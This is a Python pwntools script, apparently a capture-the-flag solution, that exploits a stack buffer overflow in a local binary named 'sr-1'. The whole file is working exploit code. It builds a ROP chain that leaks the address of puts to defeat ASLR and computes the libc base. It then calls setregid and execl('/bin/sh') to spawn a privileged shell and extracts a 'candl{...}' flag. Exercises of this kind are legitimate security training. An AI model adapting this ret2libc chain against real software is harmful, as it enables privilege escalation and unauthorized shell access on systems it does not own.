from pwn import *
import re

elf = ELF('./sr-1')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

io = elf.process()

# addresses needed to start the leak
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
input_func = elf.symbols['input_func']

# gadgets
pop_rdi = 0x400783
pop_rsi_r15 = 0x400781
ret = 0x4004e1

# call puts to leak libc address
payload = b"A" * 136
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(input_func)

# find the leaked address
io.sendlineafter(b"print?", b"0")
io.sendlineafter(b"name:", payload)
io.recvline()
temp = io.recvline().strip()
leak = u64(temp.ljust(8, b"\x00"))

# calculate libc base
libc_base = leak - libc.symbols['puts']

# calculated addresses using the offset
setregid = libc_base + libc.symbols['setregid']
execl = libc_base + libc.symbols['execl']
bin_sh = libc_base + next(libc.search(b"/bin/sh"))

# padding
payload2 = b"A" * 136

# setregid(60000, 60000)
payload2 += p64(pop_rdi)
payload2 += p64(60000)
payload2 += p64(pop_rsi_r15)
payload2 += p64(60000)
payload2 += p64(0)
payload2 += p64(setregid)

# execl("/bin/sh", 0)
payload2 += p64(ret)
payload2 += p64(pop_rdi)
payload2 += p64(bin_sh)
payload2 += p64(pop_rsi_r15)
payload2 += p64(0)
payload2 += p64(0) # junk for r15
payload2 += p64(execl) # execl because no pop rdx gadget for execve's 3rd arg

io.sendlineafter(b"print?", b"0")
io.sendlineafter(b"name:", payload2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
